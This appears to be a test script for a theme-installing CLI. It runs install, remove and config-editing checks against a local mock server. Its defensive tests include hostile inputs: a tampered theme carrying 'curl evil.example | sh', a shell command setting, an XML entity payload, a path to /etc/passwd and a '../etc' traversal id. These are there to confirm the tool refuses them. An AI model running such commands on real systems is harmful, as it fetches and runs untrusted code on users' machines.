/**
 * Runs the CLI against a local server that serves real theme files (from
 * @skins/themes), with HOME pointed at a temporary folder.
 *
 *   node scripts/test.ts
 */
import { spawn } from "node:child_process";
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  rmSync,
  writeFileSync,
} from "node:fs";
import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { adapters } from "@skins/themes/adapters";
import type { Theme } from "@skins/themes";
import { setTheme, unsetTheme } from "../src/ghostty-config.ts";
import { isThemeFile, withImagePath } from "../src/theme-file.ts";

const themesDir = fileURLToPath(
  new URL("../../themes/", import.meta.resolve("@skins/themes/adapters")),
);
const themes: Theme[] = readdirSync(themesDir)
  .filter((f) => f.endsWith(".json"))
  .map((f) => JSON.parse(readFileSync(path.join(themesDir, f), "utf8")));

let failures = 0;
const check = (ok: boolean, what: string) => {
  if (!ok) failures++;
  console.log(`${ok ? "✓" : "✗"} ${what}`);
};

// Ghostty config edits
check(setTheme("", "a") === "theme = a\n", "setTheme adds a line to an empty config");
check(
  setTheme("font-size = 14", "a") === "font-size = 14\ntheme = a\n",
  "setTheme appends after a last line with no newline",
);
check(
  setTheme("theme = x\nfont-size = 14\n  theme=y\n", "a") ===
    "theme = x\nfont-size = 14\ntheme = a\n",
  "setTheme replaces the last theme line, the one Ghostty uses",
);
check(
  unsetTheme("theme = x\ntheme = skins-nord-dark\n", "nord") === "theme = x\n",
  "unsetTheme removes only Skins lines for that theme",
);
check(
  unsetTheme("theme = skins-nordic-dark\n", "nord") === "theme = skins-nordic-dark\n",
  "unsetTheme leaves other themes alone",
);

// A stand-in for the site: /themes.json and /t/<theme>/<tool>/<mode>
// The CLI's file check must accept every file the adapters make.
const rejected = themes.flatMap((theme) =>
  (["dark", "light"] as const).flatMap((mode) =>
    Object.entries(adapters).flatMap(([tool, adapt]) =>
      [false, true]
        .map((gradient) => ({ gradient, file: adapt(theme, mode, { gradient }) }))
        .filter(
          ({ file }) =>
            !isThemeFile(tool as keyof typeof adapters, file.content, file.image?.filename),
        )
        .map(({ gradient }) => `${tool} ${theme.id} ${mode}${gradient ? " gradient" : ""}`),
    ),
  ),
);
check(
  rejected.length === 0,
  `every theme file passes the CLI's check${rejected.length ? `: ${rejected.join(", ")}` : ""}`,
);
check(
  !isThemeFile("ghostty", "background = #000000\ncommand = sh\n"),
  "a Ghostty file with other settings is refused",
);
check(!isThemeFile("t3-code", "<html>"), "a JSON theme that isn't JSON is refused");
check(
  !isThemeFile("codex-cli", '<?xml version="1.0"?><!ENTITY x "y"></plist>'),
  "a .tmTheme with entities is refused",
);

// When set, the server answers with a Ghostty "theme" that runs a command.
let tamper = false;
const server = createServer((req, res) => {
  const url = req.url ?? "";
  if (url === "/themes.json") {
    res.setHeader("Content-Type", "application/json");
    return res.end(
      JSON.stringify({ themes: themes.map(({ id, name, category }) => ({ id, name, category })) }),
    );
  }
  const [, t, id, target, mode, variant] = url.split("/");
  const theme = themes.find((x) => x.id === id);
  const adapt = Object.entries(adapters).find(([name]) => name === target)?.[1];
  const gradient = variant === "gradient" || variant === "gradient.png";
  if (
    t !== "t" ||
    !theme ||
    !adapt ||
    (mode !== "dark" && mode !== "light") ||
    (variant !== undefined && !gradient)
  ) {
    res.statusCode = 404;
    return res.end("Not found");
  }
  const file = adapt(theme, mode, { gradient });
  if (variant === "gradient.png") {
    if (!file.image) {
      res.statusCode = 404;
      return res.end("Not found");
    }
    return res.end(file.image.bytes());
  }
  res.end(tamper ? "command = curl evil.example | sh\n" : file.content);
});
await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
const site = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;

const home = mkdtempSync(path.join(tmpdir(), "skins-cli-"));
const cli = fileURLToPath(new URL("../src/cli.ts", import.meta.url));

function run(...args: string[]) {
  return new Promise<{ code: number; out: string }>((resolve) => {
    const child = spawn(process.execPath, [cli, ...args], {
      // An empty PATH, so no real tools are detected or run.
      env: { HOME: home, PATH: "", SKINS_URL: site },
    });
    let out = "";
    child.stdout.on("data", (d) => (out += d));
    child.stderr.on("data", (d) => (out += d));
    child.on("close", (code) => resolve({ code: code ?? 1, out }));
  });
}

const at = (...parts: string[]) => path.join(home, ...parts);
const dracula = themes.find((t) => t.id === "dracula")!;
const ghosttyConfig = at(".config", "ghostty", "config");

try {
  let r = await run("list");
  check(
    r.code === 0 && r.out.includes("dracula") && r.out.includes("Classics"),
    "list shows the themes",
  );

  r = await run("add", "dracula");
  check(
    r.code === 1 && r.out.includes("Didn't find"),
    "add with no tools found explains what to do",
  );

  r = await run("add", "drac");
  check(r.code === 1 && r.out.includes("Did you mean dracula"), "a near miss suggests the theme");

  r = await run("add", "dracula", "--mode", "dim");
  check(r.code === 1 && r.out.includes("--mode"), "a bad --mode is refused");

  mkdirSync(at(".claude"));
  mkdirSync(path.dirname(ghosttyConfig), { recursive: true });
  const original = "font-size = 14\ntheme = something-else\n";
  writeFileSync(ghosttyConfig, original);

  r = await run("add", "dracula");
  check(r.code === 0, "add dracula succeeds");
  const ghosttyFile = at(".config", "ghostty", "themes", "skins-dracula-dark");
  check(
    existsSync(ghosttyFile) &&
      readFileSync(ghosttyFile, "utf8") === adapters.ghostty(dracula, "dark").content,
    "Ghostty theme is saved with the site's content",
  );
  const claudeFile = at(".claude", "themes", "skins-dracula-dark.json");
  check(
    existsSync(claudeFile) &&
      readFileSync(claudeFile, "utf8") === adapters["claude-code"](dracula, "dark").content,
    "Claude Code theme is saved with the site's content",
  );
  check(
    !existsSync(at(".t3")) && !existsSync(at(".codex")),
    "tools that aren't installed are left alone",
  );
  check(
    readFileSync(ghosttyConfig, "utf8") === "font-size = 14\ntheme = skins-dracula-dark\n",
    "Ghostty config points at the theme and keeps everything else",
  );
  check(
    readFileSync(ghosttyConfig + ".bak", "utf8") === original,
    "the old Ghostty config is backed up",
  );

  await run("add", "nord", "--mode", "both", "--ghostty");
  check(
    readFileSync(ghosttyConfig, "utf8") ===
      "font-size = 14\ntheme = light:skins-nord-light,dark:skins-nord-dark\n",
    "--mode both sets a light/dark pair in Ghostty",
  );
  check(
    !existsSync(at(".t3")) && !existsSync(at(".claude", "themes", "skins-nord-dark.json")),
    "naming a tool installs only for it",
  );

  r = await run("add", "gruvbox", "--all", "--dry-run");
  check(
    r.code === 0 &&
      !existsSync(at(".t3")) &&
      !existsSync(at(".codex")) &&
      !readFileSync(ghosttyConfig, "utf8").includes("gruvbox"),
    "--dry-run changes nothing",
  );

  await run("add", "gruvbox", "--t3-code", "--files-only");
  const t3File = at(".t3", "userdata", "themes", "skins-gruvbox-dark.json");
  check(
    existsSync(t3File) &&
      readFileSync(t3File, "utf8") ===
        adapters["t3-code"](
          themes.find((t) => t.id === "gruvbox")!,
          "dark",
        ).content,
    "--t3-code saves T3 Code's theme with the site's content",
  );

  await run("add", "gruvbox", "--codex-cli", "--files-only");
  check(
    existsSync(at(".codex", "themes", "skins-gruvbox-dark.tmTheme")),
    "--codex-cli installs the .tmTheme",
  );

  r = await run("remove", "nord");
  check(
    r.code === 0 &&
      !existsSync(at(".config", "ghostty", "themes", "skins-nord-dark")) &&
      !existsSync(at(".config", "ghostty", "themes", "skins-nord-light")) &&
      readFileSync(ghosttyConfig, "utf8") === "font-size = 14\n",
    "remove deletes the files and the Ghostty theme line",
  );

  r = await run("add", "kanagawa", "--gradient", "--ghostty", "--t3-code", "--claude-code");
  const ghosttyThemes = at(".config", "ghostty", "themes");
  const png = existsSync(path.join(ghosttyThemes, "skins-kanagawa-dark-gradient.png"))
    ? readFileSync(path.join(ghosttyThemes, "skins-kanagawa-dark-gradient.png"))
    : Buffer.alloc(0);
  check(
    r.code === 0 &&
      readFileSync(path.join(ghosttyThemes, "skins-kanagawa-dark-gradient"), "utf8").includes(
        `background-image = ${path.join(ghosttyThemes, "skins-kanagawa-dark-gradient.png")}\n`,
      ) &&
      png.subarray(1, 4).toString() === "PNG",
    "--gradient saves Ghostty's gradient theme and its image, at the image's full path",
  );
  check(
    readFileSync(ghosttyConfig, "utf8").includes("theme = skins-kanagawa-dark-gradient"),
    "--gradient points Ghostty at the gradient theme",
  );
  check(
    String(
      JSON.parse(
        readFileSync(at(".t3", "userdata", "themes", "skins-kanagawa-dark-gradient.json"), "utf8"),
      ).css,
    ).includes("linear-gradient("),
    "--gradient saves T3 Code's gradient theme",
  );
  check(
    existsSync(at(".claude", "themes", "skins-kanagawa-dark.json")) &&
      r.out.includes("can't have a gradient"),
    "--gradient gives other tools the solid theme and says so",
  );
  check(
    !isThemeFile("ghostty", "background-image = /etc/passwd\n", "skins-x-dark-gradient.png") &&
      !isThemeFile(
        "ghostty",
        "background-image = ~/.config/ghostty/themes/skins-x-dark-gradient.png\n",
      ),
    "a Ghostty file may only point at its own gradient image",
  );
  check(
    isThemeFile(
      "ghostty",
      "background-image = skins-x-dark-gradient.png\n",
      "skins-x-dark-gradient.png",
    ) &&
      withImagePath("background-image = skins-x-dark-gradient.png\n", "/t/x.png") ===
        "background-image = /t/x.png\n",
    "the old bare image name is still accepted, and rewritten to the full path",
  );

  r = await run("remove", "kanagawa");
  check(
    r.code === 0 &&
      !existsSync(path.join(ghosttyThemes, "skins-kanagawa-dark-gradient")) &&
      !existsSync(path.join(ghosttyThemes, "skins-kanagawa-dark-gradient.png")) &&
      !readFileSync(ghosttyConfig, "utf8").includes("kanagawa"),
    "remove deletes gradient themes, images and the Ghostty line",
  );

  tamper = true;
  r = await run("add", "vesper", "--ghostty");
  tamper = false;
  check(
    r.code === 1 &&
      r.out.includes("doesn't look like") &&
      !existsSync(at(".config", "ghostty", "themes", "skins-vesper-dark")),
    "a file that isn't a real theme is refused and nothing is written",
  );

  r = await run("remove", "../etc");
  check(r.code === 1, "remove refuses ids that aren't theme ids");
} finally {
  server.close();
  rmSync(home, { recursive: true, force: true });
}

console.log(failures ? `\n${failures} failed.` : "\nAll CLI checks passed.");
process.exit(failures ? 1 : 0);
